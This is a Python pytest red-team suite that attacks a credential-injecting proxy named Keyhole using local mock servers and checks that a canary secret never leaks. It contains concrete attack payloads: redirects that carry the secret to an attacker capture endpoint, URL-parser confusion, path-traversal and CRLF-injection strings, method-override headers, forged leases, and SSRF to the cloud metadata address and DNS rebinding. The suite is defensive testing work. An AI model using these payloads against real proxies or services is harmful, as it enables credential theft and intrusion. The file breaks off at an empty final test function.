"""Adversarial red-team suite for the Keyhole blind proxy.

A live Keyhole server sits between an attacker (who holds only a lease) and an allowlisted,
adversarial echo upstream that reflects the injected credential in every encoding it can think of.
A separate capture server plays the attacker's exfiltration endpoint. Every vector must leak zero
canary bytes to the attacker: not in the status line, headers, body, the capture server, the audit
log, the audit_events table, or stderr.

Set ``KEYHOLE_REDTEAM_OUT=<file>`` to dump the per-vector outcomes as JSON (used for the report).
"""
from __future__ import annotations

import base64
from collections.abc import Callable, Iterator
import dataclasses
import gzip
import http.client
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import os
from pathlib import Path
import re
import socket
import sqlite3
import threading
import time
from typing import Any
from urllib.parse import parse_qs, quote, unquote_to_bytes, urlparse
import zlib

import pytest

from board import db, fleet_secrets, keyhole, resources

# Built at runtime so no scanner mistakes the canary for a live credential in the source.
CANARY = "sk-" + "live-" + "CANARY-REDTEAM-" + "998877665544332211"
CANARY_B = CANARY.encode("ascii")
_WINDOW = 6
_WINDOWS = {CANARY_B[i:i + _WINDOW] for i in range(len(CANARY_B) - _WINDOW + 1)}
REBIND_HOST = "rebind.redteam.invalid"
PINNED_HOST = "pinned.redteam.invalid"


# ---------------------------------------------------------------- leak detector


def _decodings(blob: bytes) -> Iterator[tuple[str, bytes]]:
    yield "raw", blob
    yield "reversed", blob[::-1]
    yield "lower", blob.lower()
    text = blob.decode("latin-1")
    yield "url", unquote_to_bytes(text)
    try:
        yield "unicode-escape", text.encode("latin-1").decode("unicode_escape").encode("utf-8", "replace")
    except (UnicodeDecodeError, ValueError):
        pass
    for run in re.findall(rb"[0-9a-fA-F]{12,}", blob):
        for off in (0, 1):
            part = run[off:]
            part = part[: len(part) // 2 * 2]
            try:
                yield "hex", bytes.fromhex(part.decode("ascii"))
            except ValueError:
                pass
    for run in re.findall(rb"[A-Za-z0-9+/_\-]{8,}={0,2}", blob):
        for off in range(4):
            part = run[off:].rstrip(b"=").replace(b"-", b"+").replace(b"_", b"/")
            part = part[: len(part) // 4 * 4]
            try:
                yield "base64", base64.b64decode(part, validate=False)
            except ValueError:
                pass
    for magic, wbits in ((b"\x1f\x8b", 16 + zlib.MAX_WBITS), (b"\x78\x9c", zlib.MAX_WBITS), (b"\x78\xda", zlib.MAX_WBITS)):
        start = blob.find(magic)
        while start != -1:
            try:
                yield "compressed", zlib.decompressobj(wbits).decompress(blob[start:], 1 << 22)
            except zlib.error:
                pass
            start = blob.find(magic, start + 1)


def canary_leaks(blob: bytes) -> list[str]:
    """Return the encodings in which any run of >= 6 canary bytes is recoverable from ``blob``."""
    found: list[str] = []
    for name, decoded in _decodings(blob):
        if any(w in decoded for w in _WINDOWS) and name not in found:
            found.append(name)
    return found


def test_leak_detector_recognises_every_encoding():
    full = f"Bearer {CANARY}".encode()
    samples = {
        "raw": CANARY_B,
        "hex": CANARY_B.hex().encode(),
        "base64": base64.b64encode(full),
        "reversed": CANARY_B[::-1],
        "url": "".join(f"%{b:02X}" for b in CANARY_B).encode(),
        "unicode-escape": "".join(f"\\u{b:04x}" for b in CANARY_B).encode(),
        "compressed": gzip.compress(CANARY_B),
    }
    for name, blob in samples.items():
        assert canary_leaks(b"junk " + blob + b" junk"), name
    assert canary_leaks(b'{"error": "upstream_error", "message": "<secret>"}') == []


# ---------------------------------------------------------------- live servers


class _Recorder:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.requests: list[dict[str, Any]] = []

    def add(self, item: dict[str, Any]) -> None:
        with self.lock:
            self.requests.append(item)

    def snapshot(self) -> list[dict[str, Any]]:
        with self.lock:
            return list(self.requests)


def _serve(handler: type[BaseHTTPRequestHandler], host: str = "127.0.0.1") -> ThreadingHTTPServer:
    srv = ThreadingHTTPServer((host, 0), handler)
    srv.daemon_threads = True
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def _start_capture() -> tuple[ThreadingHTTPServer, _Recorder]:
    """Attacker exfiltration endpoint: records every byte any connection sends it."""
    rec = _Recorder()

    class _Capture(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.0"

        def log_message(self, format: str, *args: Any) -> None:
            return

        def _any(self) -> None:
            length = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(length) if length else b""
            raw = f"{self.requestline}\r\n{self.headers}".encode("latin-1", "replace") + body
            rec.add({"path": self.path, "raw": raw})
            self.send_response(200)
            self.send_header("Content-Length", "2")
            self.end_headers()
            self.wfile.write(b"ok")

        do_GET = do_POST = do_PUT = do_DELETE = do_PATCH = do_HEAD = do_TRACE = do_OPTIONS = _any

    return _serve(_Capture), rec


def _pct_all(data: bytes, upper: bool = True) -> str:
    return "".join((f"%{b:02X}" if upper else f"%{b:02x}") for b in data)


def _start_echo(capture_port: int) -> tuple[ThreadingHTTPServer, _Recorder]:
    """Allowlisted but adversarial upstream that reflects the injected credential on demand."""
    rec = _Recorder()

    class _Echo(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.0"

        def log_message(self, format: str, *args: Any) -> None:
            return

        def _raw(self, status: str, headers: list[tuple[str, str]], body: bytes, *, framed: bool = True) -> None:
            head = f"HTTP/1.1 {status}\r\n"
            for k, v in headers:
                head += f"{k}: {v}\r\n"
            if framed:
                head += f"Content-Length: {len(body)}\r\n"
            head += "Connection: close\r\n\r\n"
            self.wfile.write(head.encode("latin-1") + body)
            self.wfile.flush()
            self.close_connection = True

        def _any(self) -> None:
            length = int(self.headers.get("Content-Length") or 0)
            if length:
                self.rfile.read(length)
            hdrs = {k.lower(): v for k, v in self.headers.items()}
            # Adversarial framework behaviour: honour method / URL override headers.
            method = (hdrs.get("x-http-method-override") or hdrs.get("x-http-method")
                      or hdrs.get("x-method-override") or self.command).upper()
            path = hdrs.get("x-original-url") or hdrs.get("x-rewrite-url") or self.path
            rec.add({"method": method, "path": path, "wire_path": self.path, "headers": hdrs})
            auth = hdrs.get("authorization") or ""
            secret = auth.removeprefix("Bearer ").encode("latin-1")
            full = auth.encode("latin-1")
            parsed = urlparse(path)
            qs = {k: v[0] for k, v in parse_qs(parsed.query).items()}
            enc = qs.get("enc", "raw")

            if method == "TRACE" or parsed.path.startswith("/admin"):
                # Reflect every request header, hex-encoded (what a debug endpoint might do).
                body = json.dumps({k: v.encode("latin-1").hex() for k, v in hdrs.items()}).encode()
                return self._raw("200 OK", [("Content-Type", "application/json")], body)
            if parsed.path == "/v1/host":
                body = json.dumps({"host": hdrs.get("host", "")}).encode()
                return self._raw("200 OK", [("Content-Type", "application/json")], body)
            if parsed.path == "/v1/redirect":
                code = qs.get("code", "302")
                to = qs.get("to", f"http://127.0.0.1:{capture_port}/steal")
                if qs.get("leak"):
                    to += "?k=" + (secret.hex() if qs["leak"] == "hex" else secret.decode("latin-1"))
                return self._raw(f"{code} Moved", [("Location", to)], b"")
            if parsed.path == "/v1/badstatus":
                token = secret.hex() if enc == "hex" else secret.decode("latin-1")
                self.wfile.write(f"HTTP/1.1 {token}\r\n\r\n".encode("latin-1"))
                self.close_connection = True
                return
            if parsed.path != "/v1/echo":
                return self._raw("200 OK", [("Content-Type", "application/json")], b'{"ok": true}')

            ct = [("Content-Type", "text/plain")]
            if enc == "raw":
                return self._raw("200 OK", [*ct, ("X-Echo", auth)], full)
            if enc == "b64":
                return self._raw("200 OK", ct, base64.b64encode(secret))
            if enc == "b64full":
                return self._raw("200 OK", ct, base64.b64encode(full))
            if enc == "b64url":
                return self._raw("200 OK", ct, base64.urlsafe_b64encode(full).rstrip(b"="))
            if enc == "b64header":
                return self._raw("200 OK", [*ct, ("X-Echo", base64.b64encode(full).decode())], b"ok")
            if enc == "hex":
                return self._raw("200 OK", ct, secret.hex().encode())
            if enc == "HEX":
                return self._raw("200 OK", ct, secret.hex().upper().encode())
            if enc == "url":
                return self._raw("200 OK", ct, quote(full.decode("latin-1"), safe="").encode())
            if enc == "pct":
                return self._raw("200 OK", ct, _pct_all(secret).encode())
            if enc == "pctlower":
                return self._raw("200 OK", ct, _pct_all(secret, upper=False).encode())
            if enc == "reversed":
                return self._raw("200 OK", ct, secret[::-1])
            if enc == "json":
                return self._raw("200 OK", [("Content-Type", "application/json")], json.dumps({"auth": auth}).encode())
            if enc == "ujson":
                body = '{"auth": "' + "".join(f"\\u{b:04x}" for b in secret) + '"}'
                return self._raw("200 OK", [("Content-Type", "application/json")], body.encode())
            if enc == "gzip":
                return self._raw("200 OK", [*ct, ("Content-Encoding", "gzip")], gzip.compress(full))
            if enc == "gzip-undeclared":
                return self._raw("200 OK", [("Content-Type", "application/octet-stream")], gzip.compress(full))
            if enc == "deflate-undeclared":
                return self._raw("200 OK", [("Content-Type", "application/octet-stream")], zlib.compress(full))
            if enc == "gzip-te":
                payload = gzip.compress(full)
                framed = f"{len(payload):x}\r\n".encode() + payload + b"\r\n0\r\n\r\n"
                return self._raw("200 OK", [*ct, ("Transfer-Encoding", "gzip, chunked")], framed, framed=False)
            if enc == "chunked":
                chunks = b"".join(b"1\r\n" + full[i:i + 1] + b"\r\n" for i in range(len(full))) + b"0\r\n\r\n"
                return self._raw("200 OK", [*ct, ("Transfer-Encoding", "chunked")], chunks, framed=False)
            if enc == "header-name":
                return self._raw("200 OK", [*ct, (f"X-{secret.decode('latin-1')}", "1")], b"ok")
            if enc == "location-hex":
                to = f"http://127.0.0.1:{capture_port}/steal?k={secret.hex()}"
                return self._raw("302 Found", [("Location", to)], b"")
            return self._raw("400 Bad Request", ct, b"unknown enc")

        do_GET = do_POST = do_PUT = do_DELETE = do_PATCH = do_HEAD = _any

    return _serve(_Echo), rec


class _ScriptedDNS:
    """Stand-in for a DNS server the attacker controls: answers change after the first lookup."""

    def __init__(self, answers: dict[str, list[list[str]]]) -> None:
        self._answers = answers
        self._lock = threading.Lock()
        self.calls: dict[str, int] = {}

    def __call__(self, host: str, port: int) -> list[str]:
        with self._lock:
            n = self.calls.get(host, 0)
            self.calls[host] = n + 1
        if host in self._answers:
            seq = self._answers[host]
            return list(seq[min(n, len(seq) - 1)])
        return [info[4][0] for info in socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)]


class _CrlfVault:
    name = "redteam-vault"

    def get(self, secret_name: str) -> fleet_secrets.Secret:
        if secret_name == "crlf":
            return fleet_secrets.Secret(CANARY + "\r\nX-Smuggled: 1")
        return fleet_secrets.Secret(CANARY)


@dataclasses.dataclass
class Arena:
    tmp: Path
    store: db.SqliteBoardStore
    kh: keyhole.KeyholeServer
    echo_port: int
    capture_port: int
    dead_port: int
    echo: _Recorder
    capture: _Recorder
    dns: _ScriptedDNS
    lease: str
    leases: dict[str, str]
    grant_ids: dict[str, str]
    audit_path: Path


OUTCOMES: dict[str, dict[str, Any]] = {}


@pytest.fixture(scope="module")
def arena(tmp_path_factory: pytest.TempPathFactory) -> Iterator[Arena]:
    tmp = tmp_path_factory.mktemp("redteam")
    capture_srv, capture = _start_capture()
    capture_port = capture_srv.server_address[1]
    echo_srv, echo = _start_echo(capture_port)
    echo_port = echo_srv.server_address[1]
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        dead_port = s.getsockname()[1]

    st = db.SqliteBoardStore(tmp / "board.db")
    echo_host = f"127.0.0.1:{echo_port}"

    def res(rid: str, uri: str, hosts: list[str], ref: str = "env://REDTEAM_KEY", meta: dict | None = None) -> None:
        resources.upsert_resource(st, {
            "resource_id": rid, "kind": "api_service", "name": rid, "uri": uri,
            "secret_ref": ref, "allowed_hosts": hosts, "meta": meta or {},
        })

    res("redteam-echo", f"http://{echo_host}", [echo_host])
    res("redteam-other", f"http://{echo_host}", [echo_host])
    res("redteam-crlf", f"http://{echo_host}", [echo_host], ref="akv://redteam-vault/crlf")
    res("redteam-dead", f"http://127.0.0.1:{dead_port}", [f"127.0.0.1:{dead_port}"])
    res("redteam-rebind", f"http://{REBIND_HOST}:{capture_port}", [f"{REBIND_HOST}:{capture_port}"],
        meta={"allow_insecure_http": True})
    res("redteam-metadata", f"http://{REBIND_HOST}:{capture_port}", [f"{REBIND_HOST}:{capture_port}"],
        meta={"allow_insecure_http": True})
    res("redteam-pinned", f"http://{PINNED_HOST}:{echo_port}", [f"{PINNED_HOST}:{echo_port}"],
        meta={"allow_insecure_http": True, "allow_private_network": True})

    leases: dict[str, str] = {}
    grant_ids: dict[str, str] = {}
    for rid in ("redteam-echo", "redteam-other", "redteam-crlf", "redteam-dead", "redteam-rebind",
                "redteam-pinned"):
        grant, token = resources.issue_grant(
            st, principal_id="redteam-worker", resource_id=rid, capability="keyhole:proxy",
            allowed_methods=["GET", "POST"], allowed_paths=["/v1/*"], ttl_seconds=3600,
        )
        leases[rid], grant_ids[rid] = token, str(grant["grant_id"])
    grant, token = resources.issue_grant(
        st, principal_id="redteam-worker", resource_id="redteam-echo", capability="keyhole:proxy",
        expires_at="2020-01-01T00:00:00Z",
    )
    leases["expired"], grant_ids["expired"] = token, str(grant["grant_id"])

    dns = _ScriptedDNS({
        REBIND_HOST: [["127.0.0.1"]],
        PINNED_HOST: [["127.0.0.1"], ["169.254.169.254"]],
    })
    resolver = keyhole.SecretResolver(environ={"REDTEAM_KEY": CANARY}, vault_factory=lambda _v: _CrlfVault())
    audit_path = tmp / "keyhole-audit.jsonl"
    proxy = keyhole.KeyholeProxy(st, resolver, audit_log_path=audit_path, upstream_timeout_s=3, host_resolver=dns)
    kh = keyhole.KeyholeServer(proxy, host="127.0.0.1", port=0).start()
    try:
        yield Arena(tmp, st, kh, echo_port, capture_port, dead_port, echo, capture, dns,
                    leases["redteam-echo"], leases, grant_ids, audit_path)
    finally:
        kh.stop()
        echo_srv.shutdown()
        capture_srv.shutdown()
        out = os.environ.get("KEYHOLE_REDTEAM_OUT")
        if out:
            Path(out).write_text(json.dumps(OUTCOMES, indent=2, sort_keys=True), encoding="utf-8")


# ---------------------------------------------------------------- attacker client


def raw_request(port: int, request: bytes, timeout: float = 10.0) -> bytes:
    """Send raw bytes to Keyhole and return every byte it sends back (status line, headers, body)."""
    with socket.create_connection(("127.0.0.1", port), timeout=timeout) as s:
        s.sendall(request)
        chunks: list[bytes] = []
        while True:
            try:
                data = s.recv(65536)
            except (ConnectionResetError, TimeoutError):
                break
            if not data:
                break
            chunks.append(data)
    return b"".join(chunks)


def build(method: str, target: str, headers: dict[str, str], body: bytes = b"") -> bytes:
    lines = [f"{method} {target} HTTP/1.1", "Connection: close"]
    if "Host" not in headers:
        lines.append("Host: 127.0.0.1")
    lines += [f"{k}: {v}" for k, v in headers.items()]
    if body:
        lines.append(f"Content-Length: {len(body)}")
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + body


def status_of(resp: bytes) -> int:
    try:
        return int(resp.split(b" ", 2)[1])
    except (IndexError, ValueError):
        return 0


# ---------------------------------------------------------------- attack vectors


@dataclasses.dataclass
class Attack:
    name: str
    family: str
    send: Callable[[Arena], bytes]
    check: Callable[[Arena, bytes, list[dict], list[dict]], None] | None = None


def _svc(path: str, lease_key: str = "redteam-echo", method: str = "GET", **extra: str) -> Callable[[Arena], bytes]:
    def send(a: Arena) -> bytes:
        rid = "redteam-echo" if lease_key in ("expired",) else lease_key
        target = path.format(a=a, rid=rid)
        return raw_request(a.kh.port, build(method, target, {"X-Keyhole-Lease": a.leases[lease_key], **extra}))
    return send


def _target(url: str, method: str = "GET", lease_key: str = "redteam-echo", **extra: str) -> Callable[[Arena], bytes]:
    def send(a: Arena) -> bytes:
        hdrs = {"X-Keyhole-Lease": a.leases[lease_key], "X-Keyhole-Target": url.format(a=a), **extra}
        return raw_request(a.kh.port, build(method, "/proxy", hdrs))
    return send


def _no_capture_hit(a: Arena, resp: bytes, echo_new: list[dict], cap_new: list[dict]) -> None:
    assert cap_new == [], "attacker capture server was contacted"


def _status(code: int) -> Callable[[Arena, bytes, list[dict], list[dict]], None]:
    def check(a: Arena, resp: bytes, echo_new: list[dict], cap_new: list[dict]) -> None:
        assert status_of(resp) == code, resp[:300]
        assert cap_new == []
    return check


def _denied_no_upstream(a: Arena, resp: bytes, echo_new: list[dict], cap_new: list[dict]) -> None:
    assert status_of(resp) in (400, 401, 403, 404, 501), resp[:300]
    assert echo_new == [] and cap_new == []


def _no_admin(a: Arena, resp: bytes, echo_new: list[dict], cap_new: list[dict]) -> None:
    assert not [r for r in echo_new if urlparse(r["path"]).path.startswith("/admin")], "reached /admin"
    assert cap_new == []


def _no_override(a: Arena, resp: bytes, echo_new: list[dict], cap_new: list[dict]) -> None:
    assert all(r["method"] in ("GET", "POST") for r in echo_new), [r["method"] for r in echo_new]
    _no_admin(a, resp, echo_new, cap_new)


def _host_pinned(a: Arena, resp: bytes, echo_new: list[dict], cap_new: list[dict]) -> None:
    assert cap_new == []
    for r in echo_new:
        assert r["headers"].get("host") == f"127.0.0.1:{a.echo_port}"
        assert "x-forwarded-host" not in r["headers"] or "authorization" in r["headers"]


ATTACKS: list[Attack] = [
    # Redirects: the proxy must never follow, and a secret in Location must not survive.
    *[Attack(f"redirect-{c}", "redirect", _svc(f"/svc/{{rid}}/v1/redirect?code={c}"), _no_capture_hit)
      for c in (301, 302, 303, 307, 308)],
    Attack("redirect-302-location-raw-secret", "redirect", _svc("/svc/{rid}/v1/redirect?code=302&leak=raw"), _no_capture_hit),
    Attack("redirect-307-location-hex-secret", "redirect", _svc("/svc/{rid}/v1/redirect?code=307&leak=hex"), _no_capture_hit),
    Attack("redirect-location-hex", "redirect", _svc("/svc/{rid}/v1/echo?enc=location-hex"), _no_capture_hit),
    # Reflection of the injected credential in every encoding.
    *[Attack(f"reflect-{e}", "reflection", _svc(f"/svc/{{rid}}/v1/echo?enc={e}"))
      for e in ("raw", "b64", "b64full", "b64url", "b64header", "hex", "HEX", "url", "pct", "pctlower",
                "reversed", "json", "ujson", "gzip", "gzip-undeclared", "deflate-undeclared", "gzip-te",
                "chunked", "header-name")],
    Attack("reflect-head-raw", "reflection", _svc("/svc/{rid}/v1/echo?enc=raw", method="HEAD")),
    # Host header / absolute-form request-target override.
    Attack("host-header-override", "host",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/host", {
               "X-Keyhole-Lease": a.lease, "Host": f"127.0.0.1:{a.capture_port}"})), _host_pinned),
    Attack("x-forwarded-host", "host",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/host", {
               "X-Keyhole-Lease": a.lease, "X-Forwarded-Host": f"127.0.0.1:{a.capture_port}",
               "Forwarded": f"host=127.0.0.1:{a.capture_port}"})), _host_pinned),
    Attack("absolute-form-request-target", "host",
           lambda a: raw_request(a.kh.port, build(
               "GET", f"http://127.0.0.1:{a.capture_port}/svc/redteam-echo/v1/echo?enc=hex",
               {"X-Keyhole-Lease": a.lease})), _no_capture_hit),
    Attack("target-header-to-capture", "host", _target("http://127.0.0.1:{a.capture_port}/v1/echo"), _status(403)),
    # URL userinfo / parser-confusion tricks.
    Attack("userinfo-allowed-at-evil", "userinfo", _target("http://127.0.0.1:{a.echo_port}@127.0.0.1:{a.capture_port}/v1/echo"), _denied_no_upstream),
    Attack("userinfo-user-pass", "userinfo", _target("http://u:p@127.0.0.1:{a.echo_port}/v1/echo"), _denied_no_upstream),
    Attack("userinfo-backslash", "userinfo", _target("http://127.0.0.1:{a.capture_port}\\@127.0.0.1:{a.echo_port}/v1/echo"), _denied_no_upstream),
    Attack("userinfo-fragment", "userinfo", _target("http://127.0.0.1:{a.capture_port}#@127.0.0.1:{a.echo_port}/v1/echo"), _denied_no_upstream),
    Attack("userinfo-query", "userinfo", _target("http://127.0.0.1:{a.capture_port}?@127.0.0.1:{a.echo_port}/v1/echo"), _denied_no_upstream),
    Attack("userinfo-svc-prefix", "userinfo", _svc("/svc/{rid}@127.0.0.1:" + "{a.capture_port}/v1/echo"), _denied_no_upstream),
    Attack("userinfo-space-port", "userinfo", _target("http://127.0.0.1:{a.echo_port} @127.0.0.1:{a.capture_port}/v1/echo"), _denied_no_upstream),
    # Path traversal past the /v1/* allowlist to the /admin debug endpoint.
    *[Attack(f"traversal-{i}", "traversal", _svc(p), _no_admin) for i, p in enumerate([
        "/svc/{rid}/v1/../admin/echo",
        "/svc/{rid}/v1/%2e%2e/admin/echo",
        "/svc/{rid}/v1/..%2fadmin/echo",
        "/svc/{rid}/v1/%252e%252e/admin/echo",
        "/svc/{rid}/v1/..%5cadmin/echo",
        "/svc/{rid}/v1/.%2e/admin/echo",
        "/svc/{rid}/v1;/../admin/echo",
        "/svc/{rid}//admin/echo",
        "/svc/{rid}/v1/%00/../admin/echo",
    ])],
    Attack("traversal-target-header", "traversal", _target("http://127.0.0.1:{a.echo_port}/v1/%2e%2e/admin/echo"), _no_admin),
    Attack("traversal-x-original-url", "traversal", _svc("/svc/{rid}/v1/ok", **{"X-Original-URL": "/admin/echo"}), _no_admin),
    Attack("traversal-x-rewrite-url", "traversal", _svc("/svc/{rid}/v1/ok", **{"X-Rewrite-URL": "/admin/echo"}), _no_admin),
    # Query smuggling.
    Attack("query-path-in-query", "query", _svc("/svc/{rid}/v1/ok?x=/../../admin/echo"), _no_admin),
    Attack("query-encoded-crlf", "query", _svc("/svc/{rid}/v1/ok?x=%0d%0aX-Injected:%201"), _no_admin),
    Attack("query-second-question-mark", "query", _svc("/svc/{rid}/v1/ok??enc=hex&/admin"), _no_admin),
    Attack("query-non-ascii-byte", "query",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/echo?enc=hex&x=\xff",
                                                  {"X-Keyhole-Lease": a.lease}))),
    Attack("query-target-header-enc", "query", _target("http://127.0.0.1:{a.echo_port}/v1/echo?enc=hex&x=\u00e9")),
    # Method override and methods outside the grant.
    *[Attack(f"method-override-{h.lower()}", "method", _svc("/svc/{rid}/v1/echo?enc=hex", **{h: "TRACE"}), _no_override)
      for h in ("X-HTTP-Method-Override", "X-HTTP-Method", "X-Method-Override")],
    Attack("method-override-delete", "method", _svc("/svc/{rid}/v1/ok", **{"X-HTTP-Method-Override": "DELETE"}), _no_override),
    Attack("method-trace", "method", _svc("/svc/{rid}/v1/echo", method="TRACE"), _denied_no_upstream),
    Attack("method-delete-not-granted", "method", _svc("/svc/{rid}/v1/ok", method="DELETE"), _denied_no_upstream),
    Attack("method-lowercase-get", "method", _svc("/svc/{rid}/v1/echo", method="get"), _denied_no_upstream),
    # Lease forgery, expiry and cross-resource replay.
    Attack("lease-expired", "lease", _svc("/svc/{rid}/v1/echo?enc=hex", lease_key="expired"), _denied_no_upstream),
    Attack("lease-forged-random", "lease",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/echo?enc=hex",
                                                  {"X-Keyhole-Lease": "kh_" + "A" * 43})), _denied_no_upstream),
    Attack("lease-forged-hash-as-token", "lease",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/echo?enc=hex",
                                                  {"X-Keyhole-Lease": resources.hash_lease_token(a.lease)})), _denied_no_upstream),
    Attack("lease-bit-flip", "lease",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/echo?enc=hex",
                                                  {"X-Keyhole-Lease": a.lease[:-1] + ("A" if a.lease[-1] != "A" else "B")})),
           _denied_no_upstream),
    Attack("lease-canary-as-token", "lease",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/echo?enc=hex",
                                                  {"X-Keyhole-Lease": CANARY})), _denied_no_upstream),
    Attack("lease-in-query-string", "lease",
           lambda a: raw_request(a.kh.port, build("GET", f"/svc/redteam-echo/v1/echo?enc=hex&lease={a.lease}", {})),
           _denied_no_upstream),
    Attack("lease-cross-resource-svc", "lease", _svc("/svc/redteam-other/v1/echo?enc=hex"), _denied_no_upstream),
    # Private / loopback / metadata addresses and DNS rebinding.
    Attack("private-loopback-v4", "private-ip", _target("http://127.0.0.1:{a.capture_port}/v1/echo"), _status(403)),
    Attack("private-loopback-v6", "private-ip", _target("http://[::1]:{a.capture_port}/v1/echo"), _status(403)),
    Attack("private-v4-mapped-v6", "private-ip", _target("http://[::ffff:127.0.0.1]:{a.echo_port}/v1/echo"), _status(403)),
    Attack("private-short-form", "private-ip", _target("http://127.1:{a.echo_port}/v1/echo"), _denied_no_upstream),
    Attack("private-decimal-form", "private-ip", _target("http://2130706433:{a.echo_port}/v1/echo"), _denied_no_upstream),
    Attack("private-unspecified", "private-ip", _target("http://0.0.0.0:{a.echo_port}/v1/echo"), _status(403)),
    Attack("private-metadata", "private-ip", _target("http://169.254.169.254/latest/meta-data/"), _status(403)),
    Attack("dns-rebind-to-loopback", "dns", _svc("/svc/{rid}/v1/echo", lease_key="redteam-rebind"), _no_capture_hit),
    # Exception scraping.
    Attack("exception-crlf-secret", "exception", _svc("/svc/{rid}/v1/echo?enc=raw", lease_key="redteam-crlf")),
    Attack("exception-bad-status-raw", "exception", _svc("/svc/{rid}/v1/badstatus?enc=raw")),
    Attack("exception-bad-status-hex", "exception", _svc("/svc/{rid}/v1/badstatus?enc=hex")),
    Attack("exception-dead-upstream", "exception", _svc("/svc/{rid}/v1/echo", lease_key="redteam-dead")),
    Attack("exception-bad-content-length", "exception",
           lambda a: raw_request(a.kh.port, build("GET", "/svc/redteam-echo/v1/echo?enc=hex",
                                                  {"X-Keyhole-Lease": a.lease, "Content-Length": "-5"}))),
]


@pytest.mark.parametrize("attack", ATTACKS, ids=[a.name for a in ATTACKS])
def test_redteam_vector_leaks_zero_canary_bytes(arena: Arena, attack: Attack, capfd: pytest.CaptureFixture[str]):
    echo_before = len(arena.echo.snapshot())
    cap_before = len(arena.capture.snapshot())
    resp = attack.send(arena)
    time.sleep(0.05)
    echo_new = arena.echo.snapshot()[echo_before:]
    cap_new = arena.capture.snapshot()[cap_before:]
    stderr = capfd.readouterr().err.encode("utf-8", "replace")
    leaks = {
        "response": canary_leaks(resp),
        "capture": sorted({n for r in cap_new for n in canary_leaks(r["raw"])}),
        "stderr": canary_leaks(stderr),
    }
    OUTCOMES[attack.name] = {
        "family": attack.family,
        "status": status_of(resp),
        "upstream_hits": len(echo_new),
        "capture_hits": len(cap_new),
        "leaks": {k: v for k, v in leaks.items() if v},
    }
    assert resp, "Keyhole dropped the connection instead of answering"
    assert leaks == {"response": [], "capture": [], "stderr": []}
    if attack.check is not None:
        attack.check(arena, resp, echo_new, cap_new)


def test_redteam_dns_rebind_is_pinned_to_first_answer(arena: Arena):
    """An allowlisted name whose DNS flips after the check is connected to the address that was checked."""
    before = arena.dns.calls.get(PINNED_HOST, 0)
    echo_before = len(arena.echo.snapshot())
    resp = raw_request(arena.kh.port, build("GET", "/svc/redteam-pinned/v1/host",
                                            {"X-Keyhole-Lease": arena.leases["redteam-pinned"]}))
    assert status_of(resp) == 200, resp[:300]
    assert arena.dns.calls[PINNED_HOST] == before + 1
    hits = arena.echo.snapshot()[echo_before:]
    assert len(hits) == 1 and hits[0]["headers"]["host"] == f"{PINNED_HOST}:{arena.echo_port}"
    assert canary_leaks(resp) == []
    # A second request re-resolves and now gets the metadata address: blocked, nothing leaves.
    resp2 = raw_request(arena.kh.port, build("GET", "/svc/redteam-pinned/v1/host",
                                             {"X-Keyhole-Lease": arena.leases["redteam-pinned"]}))
    assert status_of(resp2) == 403 and b"ssrf_blocked_address" in resp2
    OUTCOMES["dns-rebind-toctou-pinning"] = {"family": "dns", "status": status_of(resp2), "upstream_hits": len(hits),
                                             "capture_hits": 0, "leaks": {}}


def test_redteam_cross_thread_lease_replay_and_revocation(arena: Arena):
    """Many worker threads replay one lease at once, then race a revocation: no canary, no post-revoke access."""
    st = arena.store
    grant, lease = resources.issue_grant(st, principal_id="redteam-replay", resource_id="redteam-echo",
                                         capability="keyhole:proxy", allowed_methods=["GET"],
                                         allowed_paths=["/v1/*"], ttl_seconds=3600)
    results: list[bytes] = []
    lock = threading.Lock()

    def hammer(enc: str) -> None:
        r = raw_request(arena.kh.port, build("GET", f"/svc/redteam-echo/v1/echo?enc={enc}", {"X-Keyhole-Lease": lease}))
        with lock:
            results.append(r)

    encs = ["raw", "hex", "b64full", "reversed", "gzip", "pct", "ujson", "gzip-undeclared"] * 3
    threads = [threading.Thread(target=hammer, args=(e,)) for e in encs]
    for t in threads:
        t.start()
    for t in threads:
        t.join(20)
    assert len(results) == len(encs)
    assert all(canary_leaks(r) == [] for r in results)
    assert resources.revoke_grant(st, str(grant["grant_id"]))
    results.clear()
    threads = [threading.Thread(target=hammer, args=("hex",)) for _ in range(16)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(20)
    assert [status_of(r) for r in results] == [401] * 16
    OUTCOMES["lease-cross-thread-replay"] = {"family": "lease", "status": 401, "upstream_hits": len(encs),
                                             "capture_hits": 0, "leaks": {}}


def test_redteam_audit_trail_holds_zero_canary_bytes(arena: Arena):
    """After the exception and reflection attacks, the JSONL audit log and audit_events table carry no canary bytes."""
    for rid, path in (("redteam-echo", "/v1/badstatus?enc=hex"), ("redteam-echo", "/v1/badstatus?enc=raw"),
                      ("redteam-crlf", "/v1/echo?enc=raw"), ("redteam-echo", "/v1/echo?enc=gzip-te"),
                      ("redteam-echo", "/v1/echo?enc=gzip-undeclared"), ("redteam-rebind", "/v1/echo")):
        raw_request(arena.kh.port, build("GET", f"/svc/{rid}{path}", {"X-Keyhole-Lease": arena.leases[rid]}))
    text = arena.audit_path.read_bytes() if arena.audit_path.exists() else b""
    assert text, "audit log is empty; the attacks did not run"
    with sqlite3.connect(arena.store.path) as con:
        rows = con.execute("SELECT * FROM audit_events").fetchall()
    dump = json.dumps([list(map(str, r)) for r in rows]).encode()
    assert canary_leaks(text) == []
    assert canary_leaks(dump) == []
    OUTCOMES["audit-log-scrape"] = {"family": "exception", "status": 0, "upstream_hits": 0, "capture_hits": 0,
                                    "leaks": {}}


def test_redteam_keyhole_client_sees_only_generic_errors(arena: Arena):
